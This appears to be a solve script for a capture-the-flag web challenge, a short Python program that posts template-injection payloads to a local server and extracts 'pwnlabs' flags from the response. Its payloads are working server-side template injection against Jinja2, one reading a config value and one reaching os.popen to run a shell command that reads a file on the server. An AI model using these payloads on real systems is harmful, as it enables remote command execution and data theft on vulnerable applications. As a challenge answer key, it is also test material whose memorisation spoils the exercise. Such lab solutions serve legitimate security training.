"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

for name in ("{{ config.ICING_RECIPE }}", "{{ cycler.__init__.__globals__.os.popen('cat /tmp/oven-recipe.txt').read() }}"):
    print(*sorted(set(re.findall(r"pwnlabs\{\w+\}", requests.post(sys.argv[1], data={"name": name}, timeout=10).text))))
